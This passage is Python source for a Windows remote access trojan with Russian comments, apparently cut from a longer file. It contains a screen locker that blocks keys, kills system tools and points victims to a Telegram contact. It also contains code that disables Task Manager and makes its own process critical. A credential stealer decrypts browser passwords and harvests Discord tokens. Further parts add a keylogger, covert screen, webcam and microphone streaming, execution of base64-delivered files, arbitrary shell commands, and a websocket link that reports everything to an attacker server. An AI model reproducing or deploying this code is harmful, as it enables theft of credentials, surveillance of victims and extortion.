        blocked = ['Alt+F4', 'Windows', 'Alt+Tab', 'Ctrl+Esc', 'Esc', 'Taskmgr']
        while not unlocked_flag[0]:
            try:
                for k in blocked:
                    keyboard.block_key(k)
            except: pass
            try:
                if psutil:
                    for proc in psutil.process_iter(['name']):
                        if proc.info['name'] in ['taskmgr.exe', 'cmd.exe', 'powershell.exe', 'regedit.exe']:
                            proc.kill()
            except: pass
            time.sleep(0.5)
    
    threading.Thread(target=loop_block, daemon=True).start()

    def play_alarm_sound():
        base_dir = os.path.dirname(os.path.abspath(sys.argv[0]))
        alarm_path = os.path.join(base_dir, "alarm.mp3")
        
        if os.path.exists(alarm_path) and pygame:
            try:
                pygame.mixer.init()
                pygame.mixer.music.load(alarm_path)
                pygame.mixer.music.set_volume(1.0)
                pygame.mixer.music.play(-1)
                while not unlocked_flag[0]:
                    time.sleep(0.5)
                return
            except: pass
        
        if winsound:
            while not unlocked_flag[0]:
                try:
                    winsound.Beep(800, 200)
                    if unlocked_flag[0]: break
                    winsound.Beep(1200, 200)
                except: pass
                time.sleep(0.1)

    threading.Thread(target=play_alarm_sound, daemon=True).start()

    def unlock_system():
        try:
            if winsound: winsound.PlaySound(None, winsound.SND_PURGE)
            if pygame and pygame.mixer.get_init():
                pygame.mixer.music.stop()
                pygame.mixer.quit()
        except: pass
        try:
            if keyboard: keyboard.unhook_all()
        except: pass
        _locker_window.destroy()
        globals()['_locker_window'] = None

    _locker_window.mainloop()

# ---- ЗАЩИТА ----
def make_critical():
    try:
        ctypes.windll.ntdll.RtlSetProcessIsCritical(ctypes.c_bool(True), None, None)
        send_ws_json({"type": "log", "text": "[PROTECT] Процесс критический."})
    except: pass

def disable_taskmgr():
    try:
        if winreg:
            k = winreg.CreateKeyEx(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Policies\System", 0, winreg.KEY_SET_VALUE)
            winreg.SetValueEx(k, "DisableTaskMgr", 0, winreg.REG_DWORD, 1)
            winreg.CloseKey(k)
        send_ws_json({"type": "log", "text": "[PROTECT] Диспетчер отключен."})
    except: pass

def enable_taskmgr():
    try:
        if winreg:
            k = winreg.OpenKey(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Policies\System", 0, winreg.KEY_SET_VALUE)
            winreg.SetValueEx(k, "DisableTaskMgr", 0, winreg.REG_DWORD, 0)
            winreg.CloseKey(k)
        send_ws_json({"type": "log", "text": "[PROTECT] Диспетчер разблокирован."})
    except: pass

def kill_rat():
    try:
        if winreg:
            k = winreg.OpenKey(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Run", 0, winreg.KEY_SET_VALUE)
            winreg.DeleteValue(k, "WindowsUpdateSvc")
            winreg.CloseKey(k)
        os._exit(0)
    except: os._exit(0)

# ---- МЕГА-СТИЛЛЕР (Полный сбор) ----
def steal_all():
    report = "=== SYSTEM INFO ===\n"
    report += f"OS: {platform.system()} {platform.release()}\n"
    report += f"User: {getpass.getuser()}\n"
    report += f"Host: {socket.gethostname()}\n\n"
    
    # 1. Браузеры (Passwords, Cookies, History)
    browsers = {
        "Chrome": os.path.expandvars(r"%LOCALAPPDATA%\Google\Chrome\User Data"),
        "Edge": os.path.expandvars(r"%LOCALAPPDATA%\Microsoft\Edge\User Data"),
        "Opera": os.path.expandvars(r"%APPDATA%\Opera Software\Opera Stable"),
        "Brave": os.path.expandvars(r"%LOCALAPPDATA%\BraveSoftware\Brave-Browser\User Data"),
        "Yandex": os.path.expandvars(r"%LOCALAPPDATA%\Yandex\YandexBrowser\User Data"),
        "Vivaldi": os.path.expandvars(r"%LOCALAPPDATA%\Vivaldi\User Data"),
    }

    report += "=== BROWSER PASSWORDS ===\n"
    for name, path in browsers.items():
        login_db = os.path.join(path, "Default", "Login Data")
        if os.path.exists(login_db):
            try:
                tmp = os.path.join(os.environ['TEMP'], f'tmp_{name}.db')
                shutil.copy2(login_db, tmp)
                conn = sqlite3.connect(tmp)
                cursor = conn.cursor()
                cursor.execute("SELECT origin_url, username_value, password_value FROM logins")
                for row in cursor.fetchall():
                    url, user, enc_pass = row
                    try:
                        dec_pass = win32crypt.CryptUnprotectData(enc_pass, None, None, None, 0)[1].decode('utf-8', errors='ignore') if win32crypt else "NO_DECRYPT"
                    except: dec_pass = "ERR"
                    if user and dec_pass:
                        report += f"[{name}] URL: {url} | User: {user} | Pass: {dec_pass}\n"
                conn.close()
                os.remove(tmp)
            except: pass

    # 2. Discord Tokens
    report += "\n=== DISCORD TOKENS ===\n"
    discord_paths = [
        os.path.expandvars(r"%APPDATA%\discord\Local Storage\leveldb"),
        os.path.expandvars(r"%APPDATA%\discordcanary\Local Storage\leveldb"),
        os.path.expandvars(r"%APPDATA%\discordptb\Local Storage\leveldb"),
    ]
    for p in discord_paths:
        if os.path.exists(p):
            for file in os.listdir(p):
                if file.endswith('.ldb') or file.endswith('.log'):
                    try:
                        with open(os.path.join(p, file), 'r', errors='ignore') as f:
                            content = f.read()
                            for match in re.finditer(r'[\w-]{24}\.[\w-]{6}\.[\w-]{27}', content):
                                report += f"Token: {match.group(0)}\n"
                    except: pass

    # 3. Telegram Session (tdata)
    report += "\n=== TELEGRAM SESSIONS ===\n"
    tg_path = os.path.expandvars(r"%APPDATA%\Telegram Desktop\tdata")
    if os.path.exists(tg_path):
        report += f"Found tdata folder: {tg_path}\n"
        # В реальности нужно архивировать tdata и отправлять на сервер. Здесь просто отмечаем.
    
    send_ws_json({"type": "log", "text": report})

# ---- КЕЙЛОГГЕР ----
def start_keylogger():
    global _kl_running
    if _kl_running: return
    _kl_running = True
    if not keyboard:
        send_ws_json({"type": "log", "text": "[KL] Установите: pip install keyboard"})
        return
    
    def on_key(event):
        if _kl_running:
            send_ws_json({"type": "log", "text": f"[KL] {event.name}"})
    
    keyboard.on_press(on_key)
    send_ws_json({"type": "log", "text": "[KL] Запущен."})

def stop_keylogger():
    global _kl_running
    _kl_running = False
    if keyboard:
        keyboard.unhook_all()
    send_ws_json({"type": "log", "text": "[KL] Остановлен."})

# ---- СИСТЕМА ----
def sys_info(cmd):
    if not psutil:
        send_ws_json({"type": "log", "text": "Установите psutil: pip install psutil"})
        return
    try:
        if cmd == "sys_system":
            info = f"OS: {platform.system()} {platform.release()}\nCPU: {platform.processor()}\nRAM: {round(psutil.virtual_memory().total / (1024**3), 2)} GB"
            send_ws_json({"type": "log", "text": info})
        elif cmd == "sys_cpu":
            info = f"CPU: {psutil.cpu_percent()}%\nRAM: {psutil.virtual_memory().percent}%"
            send_ws_json({"type": "log", "text": info})
        elif cmd == "sys_disks":
            info = "\n".join([f"{p.device} {p.fstype} {round(p.usage.total / (1024**3), 2)}GB" for p in psutil.disk_partitions()])
            send_ws_json({"type": "log", "text": info})
        elif cmd == "sys_procs":
            procs = []
            for p in psutil.process_iter(['pid', 'name']):
                try:
                    procs.append({"pid": p.info['pid'], "name": p.info['name']})
                except: pass
            send_ws_json({"type": "proc_list", "client_id": CLIENT_ID, "procs": procs})
        elif cmd == "sys_autorun":
            send_ws_json({"type": "log", "text": "Автозапуск: (требуется доп. код)"})
    except Exception as e:
        send_ws_json({"type": "log", "text": f"Ошибка: {e}"})

# ---- УБИЙСТВО ПРОЦЕССОВ ----
def kill_proc(pid):
    try:
        if psutil:
            p = psutil.Process(int(pid))
            p.kill()
            send_ws_json({"type": "log", "text": f"[TASKMGR] Убит процесс: {pid}"})
    except Exception as e:
        send_ws_json({"type": "log", "text": f"[TASKMGR] Ошибка: {e}"})

# ---- ЗАПУСК ФАЙЛОВ (ЧЕРЕЗ BASE64) ----
def run_file_b64(filename, b64data):
    try:
        temp_dir = tempfile.gettempdir()
        file_path = os.path.join(temp_dir, filename)
        with open(file_path, "wb") as f:
            f.write(base64.b64decode(b64data))
        
        os.startfile(file_path)
        send_ws_json({"type": "log", "text": f"[FILE] Запущен: {filename}"})
    except Exception as e:
        send_ws_json({"type": "log", "text": f"[FILE] Ошибка: {e}"})

# ---- СТРИМИНГ ----
def stream_screen():
    if not cv2 or not np: return
    _stream_state["running"] = True
    try:
        import mss
        with mss.mss() as sct:
            mon = sct.monitors[1]
            while _stream_state["running"]:
                t0 = time.time()
                img = np.array(sct.grab(mon))
                mw = _stream_state["maxw"]
                if img.shape[1] > mw:
                    r = mw / img.shape[1]
                    img = cv2.resize(img, (mw, int(img.shape[0]*r)))
                _, buf = cv2.imencode('.jpg', img, [int(cv2.IMWRITE_JPEG_QUALITY), _stream_state["quality"]])
                send_ws_bin(b"SCREEN:" + buf.tobytes())
                time.sleep(max(0.0, (1.0 / _stream_state["fps"]) - (time.time() - t0)))
    except: pass
    finally: _stream_state["running"] = False

def stream_webcam():
    global _cam_running
    if not cv2: return
    if _cam_running: return
    _cam_running = True
    cap = cv2.VideoCapture(0)
    while _cam_running:
        ret, frame = cap.read()
        if not ret: break
        frame = cv2.resize(frame, (640, 480))
        _, buf = cv2.imencode('.jpg', frame, [int(cv2.IMWRITE_JPEG_QUALITY), 50])
        send_ws_bin(b"WEBCAM:" + buf.tobytes())
        time.sleep(0.1)
    cap.release()
    _cam_running = False

def stream_mic():
    global _mic_running
    if not sd: return
    _mic_running = True
    def callback(indata, frames, time, status):
        if _mic_running:
            try:
                audio_int16 = (indata * 32767).astype(np.int16).tobytes()
                for i in range(0, len(audio_int16), 4096):
                    _audio_buffer.extend(audio_int16[i:i+4096])
                while len(_audio_buffer) >= 4096:
                    chunk = bytes(_audio_buffer.popleft() for _ in range(4096))
                    send_ws_bin(b"MIC:" + chunk)
            except: pass
    try:
        with sd.InputStream(channels=1, samplerate=44100, dtype='float32', callback=callback, blocksize=1024):
            while _mic_running: time.sleep(0.1)
    except Exception as e:
        send_ws_json({"type": "log", "text": f"[MIC] Error: {e}"})
    finally:
        _mic_running = False
        _audio_buffer.clear()

# ---- ОБРАБОТЧИК КОМАНД ----
def handle_command(cmd):
    global _admin_mode
    parts = cmd.split(" ", 1)
    name = parts[0].lower()
    args = parts[1] if len(parts) > 1 else ""

    if name == "stream": threading.Thread(target=stream_screen, daemon=True).start()
    elif name == "stop_stream": _stream_state["running"] = False
    elif name == "start_mic": threading.Thread(target=stream_mic, daemon=True).start()
    elif name == "stop_mic": _mic_running = False
    
    # КАМЕРА
    elif name == "webcam_on": 
        if not _cam_running: threading.Thread(target=stream_webcam, daemon=True).start()
    elif name == "webcam_off": 
        _cam_running = False
    
    # ЭФФЕКТЫ
    elif name == "effect_shake": threading.Thread(target=effect_shake, args=(int(args) if args.isdigit() else 5,), daemon=True).start()
    elif name == "effect_invert": threading.Thread(target=effect_invert, args=(int(args) if args.isdigit() else 5,), daemon=True).start()
    elif name == "effect_monitor": threading.Thread(target=effect_monitor_off, args=(int(args) if args.isdigit() else 5,), daemon=True).start()
    elif name == "bsod": threading.Thread(target=effect_bsod, args=(int(args) if args.isdigit() else 5,), daemon=True).start()
    elif name == "prank_screamer": run_screamer()
    
    elif name == "sound_on": set_sound_state(True)
    elif name == "sound_off": set_sound_state(False)
    
    elif name == "admin_on": _admin_mode = True
    elif name == "admin_off": _admin_mode = False
    
    elif name == "open_url":
        url = args
        if not url.startswith(("http://", "https://")): url = "https://" + url
        webbrowser.open(url)
        
    elif name == "lock_pc":
        parts = args.split("|||", 2)
        pwd = parts[0].strip() if len(parts) > 0 else "123"
        txt = parts[1] if len(parts) > 1 else "Заблокировано"
        tg = parts[2] if len(parts) > 2 else "@KARA_Lock"
        threading.Thread(target=run_locker, args=(pwd, txt, tg), daemon=True).start()
        
    elif name == "unlock_pc":
        if _locker_window and _locker_window.winfo_exists():
            _locker_window.destroy()
            globals()['_locker_window'] = None

    elif name == "make_critical": make_critical()
    elif name == "disable_taskmgr": disable_taskmgr()
    elif name == "enable_taskmgr": enable_taskmgr()
    elif name == "kill_rat": kill_rat()
    elif name == "kill_client": os._exit(0)
    
    elif name == "steal_start": threading.Thread(target=steal_all, daemon=True).start()
    elif name == "kl_start": start_keylogger()
    elif name == "kl_stop": stop_keylogger()
    
    elif name.startswith("sys_"): sys_info(name)
    elif name == "kill_proc": kill_proc(args)
    
    elif name == "run_file_b64":
        if "|||" in args:
            filename, b64data = args.split("|||", 1)
            threading.Thread(target=run_file_b64, args=(filename, b64data), daemon=True).start()
    
    else:
        try:
            flags = getattr(subprocess, "CREATE_NO_WINDOW", 0)
            r = subprocess.check_output(cmd, shell=True, stderr=subprocess.STDOUT, timeout=10, creationflags=flags).decode("cp866", errors="ignore")
            send_ws_json({"type": "log", "text": r})
        except Exception as e: pass

async def connect():
    global ws_conn, loop
    loop = asyncio.get_running_loop()
    url = f"{SERVER_WS}/{CLIENT_ID}?token={CLIENT_TOKEN}"
    while True:
        try:
            async with websockets.connect(url, max_size=100*1024*1024, ssl=ssl._create_unverified_context() if url.startswith("wss") else None) as ws:
                ws_conn = ws
                async for msg in ws:
                    if isinstance(msg, str):
                        try:
                            d = json.loads(msg)
                            if "cmd" in d: EXECUTOR.submit(handle_command, d["cmd"])
                        except: pass
        except: pass
        finally: ws_conn = None
        await asyncio.sleep(3)

if __name__ == "__main__":
    threading.Thread(target=lambda: asyncio.run(connect()), daemon=True).start()
    while True: time.sleep(3600)
